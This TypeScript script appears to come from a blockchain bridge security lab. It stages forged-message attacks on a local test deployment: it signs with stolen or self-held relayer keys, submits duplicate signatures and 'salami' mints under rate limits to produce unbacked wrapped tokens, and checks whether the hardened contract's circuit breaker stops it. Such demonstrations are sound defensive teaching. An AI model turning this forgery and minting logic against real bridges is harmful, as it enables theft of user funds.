// ATTACK 2 — Forged message / compromised relayer: mint wTOK for a deposit that never happened.
//
// Naive:    the single relayer key leaked -> sign anything -> unlimited mint.
// Hardened: escalating attacker capability
//   A. attacker signs with own key               (no keys stolen)
//   B. 1 stolen relayer key                      (below threshold M)
//   C. 1 stolen key, signature submitted twice   (try to double count)
//   D. M stolen keys = threshold compromised     (multisig broken -> rate limit / breaker must bound loss)
//      D1 "salami": many mints just under the limits
//      D2 one more mint -> circuit breaker trips, bridge paused, mint quarantined
//      D3 anything after that -> BridgePaused
//   SKIP_THRESHOLD=1 skips scenario D (which leaves the bridge paused).
import { Wallet, Contract, getBytes, solidityPackedKeccak256, parseUnits, formatUnits } from "ethers";
import { ATTACKER_KEY, RELAYER_KEY, RELAYER_KEYS, CHAIN_A_ID, CHAIN_B_ID } from "./config.js";
import {
  loadAbi, loadDeployments, providers, mintContractName, reason, saveResult, hardenedMessageHash, signSorted,
} from "./lib.js";

async function main() {
  const addrs = loadDeployments();
  const { providerA, providerB } = providers();
  console.log(`=== Forged-message attack against the ${addrs.mode.toUpperCase()} bridge ===`);

  const attacker = new Wallet(ATTACKER_KEY, providerB);
  const mint = new Contract(addrs.mint, loadAbi(mintContractName(addrs.mode)), attacker);
  const wrapped = new Contract(addrs.wrapped, loadAbi("WrappedToken"), providerB);
  const token = new Contract(addrs.token, loadAbi("TestToken"), providerA);

  const target = parseUnits("1000000", 18);
  const steps: { scenario: string; accepted: boolean; minted: string; reason?: string }[] = [];
  const startBal = await wrapped.balanceOf(attacker.address);

  if (addrs.mode === "naive") {
    const stolenRelayerKey = new Wallet(RELAYER_KEY); // pretend this leaked
    const hash = solidityPackedKeccak256(["address", "uint256"], [attacker.address, target]);
    const signature = await stolenRelayerKey.signMessage(getBytes(hash));
    console.log("Forged a signature for 1,000,000 wTOK using the stolen relayer key");
    try {
      await (await mint.mintWithSignature(attacker.address, target, signature)).wait();
      steps.push({ scenario: "1 stolen key (= all keys)", accepted: true, minted: "1000000" });
      console.log("Mint contract ACCEPTED the forged message");
    } catch (e) {
      steps.push({ scenario: "1 stolen key (= all keys)", accepted: false, minted: "0", reason: reason(e) });
      console.log(`REJECTED -> ${reason(e)}`);
    }
  } else {
    let fakeId = 1_000_000n + BigInt(Math.floor(Math.random() * 1e6)); // deposit IDs that never happened on Chain A
    const hashFor = (amount: bigint, id: bigint) =>
      hardenedMessageHash({
        sourceChainId: CHAIN_A_ID, sourceBridge: addrs.lock, destChainId: CHAIN_B_ID,
        destContract: addrs.mint, to: attacker.address, amount, depositId: id,
      });

    async function attempt(scenario: string, amount: bigint, signers: Wallet[], dupFirst = false) {
      const id = fakeId++;
      let sigs = await signSorted(hashFor(amount, id), signers);
      if (dupFirst) sigs = [sigs[0], sigs[0]];
      const before = await wrapped.balanceOf(attacker.address);
      try {
        const receipt = await (await mint.mintWithSignatures(attacker.address, amount, id, sigs)).wait();
        const gained = (await wrapped.balanceOf(attacker.address)) - before;
        const tripped = receipt.logs.some((l: any) => mint.interface.parseLog(l)?.name === "CircuitBreakerTripped");
        steps.push({ scenario, accepted: gained > 0n, minted: formatUnits(gained, 18), reason: tripped ? "CircuitBreakerTripped (quarantined, bridge paused)" : undefined });
        console.log(`${scenario}: ${tripped ? "CIRCUIT BREAKER TRIPPED -> 0 minted, bridge paused" : `ACCEPTED -> +${formatUnits(gained, 18)} wTOK`}`);
      } catch (e) {
        steps.push({ scenario, accepted: false, minted: "0", reason: reason(e) });
        console.log(`${scenario}: REJECTED -> ${reason(e)}`);
      }
    }

    const stolen = RELAYER_KEYS.map((k) => new Wallet(k));
    console.log(`Bridge requires ${addrs.threshold}-of-${addrs.relayers.length} relayer signatures\n`);

    await attempt("A. Attacker's own key", target, [new Wallet(ATTACKER_KEY)]);
    await attempt("B. 1 stolen relayer key", target, stolen.slice(0, 1));
    await attempt("C. 1 stolen key submitted twice", target, stolen.slice(0, 1), true);

    if (process.env.SKIP_THRESHOLD !== "1") {
      const keys = stolen.slice(0, addrs.threshold);
      console.log(`\n--- Scenario D: attacker now holds ${keys.length} keys (threshold reached) ---`);
      const maxPerTx: bigint = await mint.maxPerTx();
      let n = 1;
      while (true) {
        const remaining: bigint = await mint.remainingInWindow();
        if (remaining === 0n || (await mint.paused())) break;
        const chunk = remaining < maxPerTx ? remaining : maxPerTx;
        await attempt(`D1. Salami mint #${n++} (under limits)`, chunk, keys);
      }
      await attempt("D2. Greedy 1,000,000 mint", target, keys);
      await attempt("D3. Mint after breaker tripped", parseUnits("1", 18), keys);
    }
  }

  const locked = await token.balanceOf(addrs.lock);
  const supply = await wrapped.totalSupply();
  const stolenTotal = (await wrapped.balanceOf(attacker.address)) - startBal;
  console.log(`\nLocked on Chain A:        ${formatUnits(locked, 18)} TOK`);
  console.log(`wTOK supply on Chain B:   ${formatUnits(supply, 18)} wTOK`);
  console.log(`Attacker gained:          ${formatUnits(stolenTotal, 18)} wTOK`);
  console.log(`Unbacked wTOK:            ${formatUnits(supply - locked, 18)}`);
  if (addrs.mode === "hardened" && (await mint.paused())) {
    console.log("\nBridge is PAUSED. Inspect with `npm run admin` and recover with ACTION=reject / ACTION=unpause.");
  }

  saveResult(`${addrs.mode}-forge`, {
    mode: addrs.mode, attack: "forge", steps, attackerGained: formatUnits(stolenTotal, 18),
    lockedOnA: formatUnits(locked, 18), supplyAfter: formatUnits(supply, 18),
    unbacked: formatUnits(supply - locked, 18),
  });
}

main().catch((err) => {
  console.error(err);
  process.exitCode = 1;
});
